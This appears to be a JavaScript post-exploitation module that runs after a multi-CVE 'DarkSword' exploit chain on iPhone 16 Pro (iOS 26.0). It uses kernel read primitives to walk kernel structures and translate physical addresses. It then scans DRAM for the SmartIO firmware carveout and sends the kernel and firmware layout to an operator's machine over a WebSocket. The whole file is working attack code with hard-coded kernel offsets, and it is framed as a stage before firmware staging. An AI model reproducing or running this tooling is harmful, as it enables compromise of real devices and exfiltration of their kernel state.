/*
 * smartio_recon.js — SmartIO carveout Stage 1 reconnaissance
 *
 * Post-exploitation payload for DarkSword JS chain
 * Target: iPhone 16 Pro (iPhone17,1), iOS 26.0 (23A341), A18 Pro (t8140)
 *
 * This is a READ-ONLY diagnostic. It does NOT:
 *   - Write to kernel memory
 *   - Modify firmware state
 *   - Trigger DMA operations
 *   - Establish persistence
 *
 * Architecture:
 *   DarkSword chain (6 CVE) achieves kernel r/w in mediaplaybackd context.
 *   This module runs AFTER the chain completes, using the r/w primitives.
 *   Results are sent to a WebSocket server on the operator's machine.
 *
 * Required interface from DarkSword (globals or passed to init):
 *   kread64(addr: BigInt)  => BigInt           — 8-byte kernel virtual read
 *   kread32(addr: BigInt)  => BigInt           — 4-byte kernel virtual read
 *   kreadbuf(addr: BigInt, len: Number) => Uint8Array  — bulk read (optional)
 *   kaslr_slide: BigInt                        — kernel ASLR slide
 *
 * If kreadbuf is unavailable, the module falls back to kread64 loops.
 * kread32 can be synthesized from kread64 if missing.
 */

// ═══════════════════════════════════════════════════════════════
//  CONFIGURATION
// ═══════════════════════════════════════════════════════════════

const WS_URL = "ws://YOUR_WINDOWS_IP:9090";

// PA scan range for carveout discovery.
// A18 Pro DRAM: typically 0x800000000+. iBoot carveouts in upper region.
// Tune these based on first-run P0 output (ttep_pa reveals DRAM layout).
const SCAN_PA_START = 0x800000000n;
const SCAN_PA_END   = 0xA00000000n;
const SCAN_PA_STEP  = 0x4000n;       // 16KB page alignment

// ═══════════════════════════════════════════════════════════════
//  KERNEL OFFSETS — iOS 26.0 (23A341) / t8140
// ═══════════════════════════════════════════════════════════════

const K = {
    kernel_pmap:     0xfffffff00b2d8530n,
    allproc:         0xfffffff00b2f10e0n,
    // pmap struct
    pmap_tte:        0x0n,    // pmap->tte  (VA of root translation table)
    pmap_ttep:       0x8n,    // pmap->ttep (PA of root translation table)
    // proc struct
    proc_pid:        0x60n,
    proc_next:       0x0n,    // LIST_ENTRY: first field = le_next
};

// ═══════════════════════════════════════════════════════════════
//  FIRMWARE OFFSETS — SmartIO 26.0
// ═══════════════════════════════════════════════════════════════

const FW = {
    patchbay_vm:        0x43000n,
    patchbay_slide_vm:  0x43025n,
    page_tables_vm:     0x22000n,
    image_size_max:     0x180000n,     // 1.5 MB
    carveout_map_size:  0x200000n,     // 2 MB

    frame_watermark:    0x7777777777777700n,
    frame_size:         0x350n,

    pte_l3_out_mask:    0xFFFFFFFFC000n,

    // for patchbay slide readout
    patchbay_hdr_size:  8,  // 4-byte tag + 4-byte u32 length (NOT u64!)
};

// ═══════════════════════════════════════════════════════════════
//  STATE
// ═══════════════════════════════════════════════════════════════

let phys2virt = 0n;
let ws = null;
const LOG = [];

// ═══════════════════════════════════════════════════════════════
//  LOGGING / REPORTING
// ═══════════════════════════════════════════════════════════════

function log(msg) {
    const line = `[recon] ${msg}`;
    LOG.push(line);
    try { console.log(line); } catch(_) {}
    if (ws && ws.readyState === 1) {
        ws.send(JSON.stringify({ type: "log", msg: line }));
    }
}

function report(obj) {
    log(`REPORT: ${JSON.stringify(obj)}`);
    if (ws && ws.readyState === 1) {
        ws.send(JSON.stringify({ type: "report", data: obj }));
    }
}

function hex(n) {
    return "0x" + n.toString(16);
}

// ═══════════════════════════════════════════════════════════════
//  PRIMITIVE WRAPPERS (adapt to your DarkSword build)
// ═══════════════════════════════════════════════════════════════

// If your DarkSword build names these differently, alias them here.
// e.g.: const kread64 = early_kread64;

function ensurePrimitives() {
    if (typeof kread64 !== "function") {
        throw new Error("kread64 not available — DarkSword chain incomplete?");
    }
    // Synthesize kread32 from kread64 if missing
    if (typeof kread32 !== "function") {
        globalThis.kread32 = (addr) => kread64(addr) & 0xFFFFFFFFn;
    }
}

function hasKreadbuf() {
    return typeof kreadbuf === "function";
}

// Fallback bulk read via kread64 loop
function kreadbuf_fallback(addr, len) {
    const buf = new Uint8Array(len);
    const dv = new DataView(buf.buffer);
    const full = Math.floor(len / 8);
    for (let i = 0; i < full; i++) {
        const val = kread64(addr + BigInt(i * 8));
        dv.setUint32(i * 8, Number(val & 0xFFFFFFFFn), true);
        dv.setUint32(i * 8 + 4, Number((val >> 32n) & 0xFFFFFFFFn), true);
    }
    const rem = len % 8;
    if (rem > 0) {
        const val = kread64(addr + BigInt(full * 8));
        for (let j = 0; j < rem; j++) {
            buf[full * 8 + j] = Number((val >> BigInt(j * 8)) & 0xFFn);
        }
    }
    return buf;
}

function readbuf(addr, len) {
    if (hasKreadbuf()) return kreadbuf(addr, len);
    return kreadbuf_fallback(addr, len);
}

// ═══════════════════════════════════════════════════════════════
//  PHASE 0: SANITY CHECK
// ═══════════════════════════════════════════════════════════════

function phase0_sanity(slide) {
    log("=== Phase 0: Sanity check ===");

    // Read kernel_pmap pointer
    const pmap_ptr_addr = K.kernel_pmap + slide;
    const pmap_ptr = kread64(pmap_ptr_addr);
    log(`kernel_pmap @ ${hex(pmap_ptr_addr)} → ${hex(pmap_ptr)}`);

    if (pmap_ptr === 0n || pmap_ptr < 0xfffffff000000000n) {
        log("FAIL: kernel_pmap read returned garbage — wrong slide or primitives broken");
        return null;
    }

    // Walk allproc to verify we can traverse kernel structures
    const allproc_addr = K.allproc + slide;
    let proc = kread64(allproc_addr);
    let found_kernel = false;
    let proc_count = 0;

    while (proc !== 0n && proc_count < 500) {
        const pid = kread32(proc + K.proc_pid);
        if (pid === 0n) {
            found_kernel = true;
            log(`PID 0 (kernel_task) found @ ${hex(proc)}`);
        }
        proc = kread64(proc + K.proc_next);
        proc_count++;
    }

    log(`Walked ${proc_count} procs, kernel_task: ${found_kernel ? "YES" : "NO"}`);
    return pmap_ptr;
}

// ═══════════════════════════════════════════════════════════════
//  PHASE 1: PHYSICAL ↔ VIRTUAL TRANSLATION
// ═══════════════════════════════════════════════════════════════

function phase1_phystokv(pmap_ptr) {
    log("=== Phase 1: PA↔KVA translation ===");

    const tte_va  = kread64(pmap_ptr + K.pmap_tte);
    const ttep_pa = kread64(pmap_ptr + K.pmap_ttep);

    log(`pmap->tte  (VA) = ${hex(tte_va)}`);
    log(`pmap->ttep (PA) = ${hex(ttep_pa)}`);

    // Sanity: VA should be in kernel address space, PA should be reasonable
    if (tte_va < 0xfffffff000000000n) {
        log("WARN: tte_va doesn't look like a kernel VA — pmap_tte offset may be wrong");
    }
    if (ttep_pa === 0n || ttep_pa > 0x10000000000n) {
        log("WARN: ttep_pa looks wrong — check pmap_ttep offset");
    }

    phys2virt = tte_va - ttep_pa;
    log(`phys2virt offset = ${hex(phys2virt)}`);
    log(`Verification: phystokv(${hex(ttep_pa)}) = ${hex(ttep_pa + phys2virt)} (should equal tte_va ${hex(tte_va)})`);

    return { tte_va, ttep_pa, phys2virt };
}

function phystokv(pa) {
    return pa + phys2virt;
}

// ═══════════════════════════════════════════════════════════════
//  PHASE 2: CARVEOUT DISCOVERY
// ═══════════════════════════════════════════════════════════════

function phase2_find_carveout(ttep_pa) {
    log("=== Phase 2: Carveout discovery ===");

    // Heuristic: use ttep_pa to estimate DRAM range.
    // The kernel page table is in DRAM. The carveout is also in DRAM.
    // Narrow the scan to ±2GB around ttep_pa.
    let scanStart = SCAN_PA_START;
    let scanEnd   = SCAN_PA_END;

    // If ttep gives us a hint about DRAM location, narrow the range
    if (ttep_pa > 0x100000000n && ttep_pa < 0x10000000000n) {
        const dram_base = ttep_pa & ~0x3FFFFFFFn;  // align to 1GB
        scanStart = dram_base;
        scanEnd = dram_base + 0x200000000n;  // +8GB range
        log(`DRAM estimated: ${hex(scanStart)} — ${hex(scanEnd)} (from ttep_pa)`);
    } else {
        log(`Using default scan range: ${hex(scanStart)} — ${hex(scanEnd)}`);
    }

    // Quick scan: read 4 bytes at patchbay offset (0x43000) for each
    // page-aligned PA. Looking for printable ASCII tag (TLV header).
    const step = FW.carveout_map_size;  // 2MB alignment — carveouts are iBoot-allocated
    const totalCandidates = Number((scanEnd - scanStart) / step);
    log(`Scanning ${totalCandidates} candidates (${hex(step)} step)...`);

    const candidates = [];

    for (let pa = scanStart; pa < scanEnd; pa += step) {
        try {
            const kva = phystokv(pa);
            const tag_word = kread32(kva + FW.patchbay_vm);
            const b0 = Number(tag_word & 0xFFn);
            const b1 = Number((tag_word >> 8n) & 0xFFn);

            // Printable uppercase ASCII in byte 0, printable in byte 1
            if (b0 >= 0x41 && b0 <= 0x5A && b1 >= 0x41 && b1 <= 0x7A) {
                const tag_str = String.fromCharCode(b0, b1,
                    Number((tag_word >> 16n) & 0xFFn),
                    Number((tag_word >> 24n) & 0xFFn));
                log(`Candidate: PA=${hex(pa)} patchbay_tag="${tag_str}"`);
                candidates.push(pa);
            }
        } catch (e) {
            // kread64 may fault on unmapped PA — skip silently
        }
    }

    log(`Quick scan done: ${candidates.length} candidate(s)`);

    // If 2MB step missed it, try 16KB step around any candidate
    if (candidates.length === 0) {
        log("Retrying with 16KB step in a narrower range...");
        // Narrow range: first 2GB of DRAM
        const narrowEnd = scanStart + 0x80000000n;  // +2GB
        for (let pa = scanStart; pa < narrowEnd; pa += SCAN_PA_STEP) {
            try {
                const kva = phystokv(pa);
                const tag_word = kread32(kva + FW.patchbay_vm);
                const b0 = Number(tag_word & 0xFFn);
                const b1 = Number((tag_word >> 8n) & 0xFFn);
                if (b0 >= 0x41 && b0 <= 0x5A && b1 >= 0x41 && b1 <= 0x7A) {
                    const tag_str = String.fromCharCode(b0, b1,
                        Number((tag_word >> 16n) & 0xFFn),
                        Number((tag_word >> 24n) & 0xFFn));
                    log(`Candidate (fine): PA=${hex(pa)} tag="${tag_str}"`);
                    candidates.push(pa);
                }
            } catch (e) {}
        }
        log(`Fine scan done: ${candidates.length} candidate(s)`);
    }

    return candidates;
}

// ═══════════════════════════════════════════════════════════════
//  PHASE 3: STRUCTURAL VERIFICATION (2-of-3 voting)
// ═══════════════════════════════════════════════════════════════

function phase3_verify(pa) {
    log(`=== Phase 3: Structural verification @ PA=${hex(pa)} ===`);
    const kva = phystokv(pa);
    let checks = 0;
    const details = {};

    // ------ Check 1: Patchbay TLV structure ------
    // Format: 4-byte ASCII tag + 4-byte u32 size + value
    const pb_kva = kva + FW.patchbay_vm;
    const tag_word = kread32(pb_kva);
    const b0 = Number(tag_word & 0xFFn);
    const b1 = Number((tag_word >> 8n) & 0xFFn);
    const b2 = Number((tag_word >> 16n) & 0xFFn);
    const b3 = Number((tag_word >> 24n) & 0xFFn);

    if (b0 >= 0x41 && b0 <= 0x5A && b1 >= 0x41 && b1 <= 0x7A) {
        const sz = Number(kread32(pb_kva + 4n));
        if (sz > 0 && sz <= 256) {
            const tag_str = String.fromCharCode(b0, b1, b2, b3);
            log(`[check1] patchbay tag="${tag_str}" size=${sz} OK`);
            details.patchbay_tag = tag_str;
            details.patchbay_first_entry_size = sz;
            checks++;
        } else {
            log(`[check1] patchbay tag OK but size=${sz} out of range`);
        }
    } else {
        log(`[check1] patchbay tag bytes not ASCII: ${b0.toString(16)} ${b1.toString(16)}`);
    }

    // ------ Check 2: Page table L1[0] valid table descriptor ------
    const l1e = kread64(kva + FW.page_tables_vm);
    details.l1e_raw = hex(l1e);

    if ((l1e & 3n) === 3n) {
        const l1e_pa = l1e & FW.pte_l3_out_mask;
        if (l1e_pa >= pa && l1e_pa < pa + FW.image_size_max) {
            log(`[check2] L1[0]=${hex(l1e)} → PA ${hex(l1e_pa)} within carveout OK`);
            details.l1e_target_pa = hex(l1e_pa);
            checks++;
        } else {
            log(`[check2] L1[0]=${hex(l1e)} → PA ${hex(l1e_pa)} OUTSIDE carveout (${hex(pa)}..${hex(pa + FW.image_size_max)})`);
        }
    } else {
        log(`[check2] L1[0]=${hex(l1e)} low bits=${Number(l1e & 3n)} — not a valid table descriptor`);
    }

    // ------ Check 3: FRAME_WATERMARK scan ------
    // Optimization: use kreadbuf if available (384 reads of 4KB vs 192K kread64 calls)
    let watermark_found = false;
    let watermark_offset = 0n;

    if (hasKreadbuf()) {
        log("[check3] Scanning for watermark via kreadbuf (4KB chunks)...");
        const CHUNK = 4096;
        for (let off = 0n; off < FW.image_size_max; off += BigInt(CHUNK)) {
            const remaining = Number(FW.image_size_max - off);
            const readLen = Math.min(CHUNK, remaining);
            let buf;
            try { buf = readbuf(kva + off, readLen); } catch (e) { continue; }
            const dv = new DataView(buf.buffer, buf.byteOffset, buf.byteLength);
            for (let i = 0; i + 8 <= buf.length; i += 8) {
                const lo = dv.getUint32(i, true);
                const hi = dv.getUint32(i + 4, true);
                // FRAME_WATERMARK = 0x7777777777777700
                if (lo === 0x77777700 && hi === 0x77777777) {
                    watermark_offset = off + BigInt(i);
                    watermark_found = true;
                    break;
                }
            }
            if (watermark_found) break;
        }
    } else {
        // Fallback: scan every FRAME_SIZE (0x350) bytes — 1736 reads max.
        // Watermark may appear at any 8-byte-aligned offset, so also check ±8 bytes.
        log("[check3] Scanning for watermark via kread64 (FRAME_SIZE steps)...");
        for (let off = 0xE8n; off + FW.frame_size <= FW.image_size_max; off += FW.frame_size) {
            // Check a small window around the expected position
            for (let delta = 0n; delta < 0x20n; delta += 8n) {
                try {
                    const val = kread64(kva + off + delta);
                    if (val === FW.frame_watermark) {
                        watermark_offset = off + delta;
                        watermark_found = true;
                        break;
                    }
                } catch (e) {}
            }
            if (watermark_found) break;
        }
        // If not found, do a thorough scan
        if (!watermark_found) {
            log("[check3] Frame-step scan missed — doing thorough scan...");
            for (let off = 0n; off < FW.image_size_max && !watermark_found; off += 8n) {
                try {
                    const val = kread64(kva + off);
                    if (val === FW.frame_watermark) {
                        watermark_offset = off;
                        watermark_found = true;
                    }
                } catch (e) {}
            }
        }
    }

    if (watermark_found) {
        log(`[check3] FRAME_WATERMARK at +${hex(watermark_offset)} OK`);
        details.watermark_offset = hex(watermark_offset);
        checks++;
    } else {
        log("[check3] FRAME_WATERMARK not found in image");
    }

    // ------ Verdict ------
    const pass = checks >= 2;
    log(`Structural verification: ${checks}/3 ${pass ? "PASS" : "FAIL"}`);
    details.checks_passed = checks;
    details.verdict = pass ? "PASS" : "FAIL";

    return { pass, checks, details };
}

// ═══════════════════════════════════════════════════════════════
//  PHASE 4: PATCHBAY SLIDE READOUT
// ═══════════════════════════════════════════════════════════════

function phase4_patchbay_slide(pa) {
    log("=== Phase 4: Patchbay slide readout ===");
    const kva = phystokv(pa);

    // Read patchbay slide value at FW_PATCHBAY_SLIDE_VM
    const slide_kva = kva + FW.patchbay_slide_vm;
    const slide_val = kread64(slide_kva);
    log(`Patchbay slide raw @ +${hex(FW.patchbay_slide_vm)} = ${hex(slide_val)}`);

    // Read first few TLV entries for diagnostics
    const pb_kva = kva + FW.patchbay_vm;
    const entries = [];

    let p = pb_kva;
    const pb_end = pb_kva + 0x100n;  // read first 256 bytes of patchbay

    for (let i = 0; i < 8 && p + 8n < pb_end; i++) {
        const tag_word = kread32(p);
        const tag_str = String.fromCharCode(
            Number(tag_word & 0xFFn),
            Number((tag_word >> 8n) & 0xFFn),
            Number((tag_word >> 16n) & 0xFFn),
            Number((tag_word >> 24n) & 0xFFn)
        );
        const entry_size = Number(kread32(p + 4n));

        if (entry_size === 0 || entry_size > 256) break;

        entries.push({ tag: tag_str, size: entry_size, offset: hex(p - pb_kva) });
        log(`TLV[${i}]: tag="${tag_str}" size=${entry_size} @ +${hex(p - pb_kva)}`);

        // Read value bytes (up to 16 bytes for display)
        if (entry_size <= 16) {
            const val_buf = readbuf(p + 8n, entry_size);
            let val_hex = "";
            for (let j = 0; j < val_buf.length; j++) val_hex += val_buf[j].toString(16).padStart(2, "0");
            log(`  value: ${val_hex}`);
            entries[entries.length - 1].value_hex = val_hex;
        }

        p += BigInt(8 + entry_size);  // 4 tag + 4 size + value
    }

    return { patchbay_slide_raw: hex(slide_val), entries };
}

// ═══════════════════════════════════════════════════════════════
//  PHASE 5: FIRMWARE HEADER DUMP (bonus diagnostics)
// ═══════════════════════════════════════════════════════════════

function phase5_fw_header_dump(pa) {
    log("=== Phase 5: Firmware header dump ===");
    const kva = phystokv(pa);

    // Read first 256 bytes of firmware image
    const header = readbuf(kva, 256);
    let hex_dump = "";
    for (let i = 0; i < header.length; i++) {
        if (i % 16 === 0 && i > 0) hex_dump += "\n";
        hex_dump += header[i].toString(16).padStart(2, "0") + " ";
    }
    log(`FW header (first 256 bytes):\n${hex_dump}`);

    // Read SmartIO version string area (if it exists)
    // Was at 0x1b3ec in 18.6.2, absent in 26.0 — verify
    try {
        const ver_buf = readbuf(kva + 0x1b3ecn, 32);
        let ver_str = "";
        for (let i = 0; i < ver_buf.length && ver_buf[i] !== 0; i++) {
            ver_str += String.fromCharCode(ver_buf[i]);
        }
        if (ver_str.length > 4 && ver_str.includes("RTKit")) {
            log(`SURPRISE: RTKit string found: "${ver_str}"`);
        } else {
            log(`Version string area: not RTKit (raw: "${ver_str.slice(0, 20)}")`);
        }
    } catch (e) {
        log("Version string area read failed (unmapped?)");
    }

    return hex_dump;
}

// ═══════════════════════════════════════════════════════════════
//  MAIN ENTRY POINT
// ═══════════════════════════════════════════════════════════════

async function smartio_recon(slide_override) {
    log("╔════════════════════════════════════════╗");
    log("║  SmartIO Stage 1 Recon — iOS 26.0      ║");
    log("║  READ-ONLY / NO WRITES / NO DMA        ║");
    log("╚════════════════════════════════════════╝");

    // Connect WebSocket for remote reporting
    try {
        ws = new WebSocket(WS_URL);
        await new Promise((resolve, reject) => {
            ws.onopen = resolve;
            ws.onerror = reject;
            setTimeout(reject, 3000);
        });
        log("WebSocket connected to operator station");
    } catch (e) {
        log("WebSocket unavailable — results only in console");
        ws = null;
    }

    // Validate primitives
    try {
        ensurePrimitives();
    } catch (e) {
        log(`FATAL: ${e.message}`);
        report({ status: "FATAL", error: e.message });
        return;
    }

    const slide = (typeof slide_override !== "undefined")
        ? BigInt(slide_override)
        : (typeof kaslr_slide !== "undefined" ? kaslr_slide : 0n);
    log(`KASLR slide = ${hex(slide)}`);

    if (slide === 0n) {
        log("WARNING: slide is 0 — either kernel is unslid (unlikely) or slide not passed");
    }

    // ---- P0: Sanity ----
    const pmap_ptr = phase0_sanity(slide);
    if (!pmap_ptr) {
        report({ status: "FAIL", phase: "P0", error: "kernel_pmap unreadable" });
        return;
    }

    // ---- P1: phystokv ----
    const p1 = phase1_phystokv(pmap_ptr);

    // ---- P2: Find carveout ----
    const candidates = phase2_find_carveout(p1.ttep_pa);
    if (candidates.length === 0) {
        log("No carveout candidates found in scan range");
        log("Try adjusting SCAN_PA_START/SCAN_PA_END based on ttep_pa");
        report({
            status: "NO_CARVEOUT",
            phase: "P2",
            ttep_pa: hex(p1.ttep_pa),
            phys2virt: hex(p1.phys2virt),
            scan_range: `${hex(SCAN_PA_START)}..${hex(SCAN_PA_END)}`,
        });
        return;
    }

    // ---- P3: Verify each candidate ----
    let verified_pa = null;
    let verify_result = null;

    for (const cand_pa of candidates) {
        const result = phase3_verify(cand_pa);
        if (result.pass) {
            verified_pa = cand_pa;
            verify_result = result;
            break;
        }
    }

    if (!verified_pa) {
        log("All candidates failed structural verification");
        report({
            status: "VERIFY_FAIL",
            phase: "P3",
            candidates_tested: candidates.length,
            ttep_pa: hex(p1.ttep_pa),
        });
        return;
    }

    log(`\nCARVEOUT VERIFIED: PA = ${hex(verified_pa)}`);

    // ---- P4: Patchbay slide ----
    const p4 = phase4_patchbay_slide(verified_pa);

    // ---- P5: FW header dump ----
    phase5_fw_header_dump(verified_pa);

    // ---- Final report ----
    const final_report = {
        status: "SUCCESS",
        target: "iPhone17,1 / iOS 26.0 (23A341) / t8140",
        kaslr_slide: hex(slide),
        kernel_pmap: hex(pmap_ptr),
        ttep_pa: hex(p1.ttep_pa),
        tte_va: hex(p1.tte_va),
        phys2virt: hex(p1.phys2virt),
        carveout_pa: hex(verified_pa),
        carveout_kva: hex(phystokv(verified_pa)),
        structural_checks: verify_result.details,
        patchbay: p4,
    };

    report(final_report);

    log("\n═══ RECON COMPLETE ═══");
    log(`Carveout PA: ${hex(verified_pa)}`);
    log(`Carveout KVA: ${hex(phystokv(verified_pa))}`);
    log(`Patchbay slide: ${p4.patchbay_slide_raw}`);
    log("Ready for Phase 2 (firmware staging) on macOS/Dopamine");

    return final_report;
}

// Export for DarkSword integration
if (typeof module !== "undefined") module.exports = { smartio_recon };
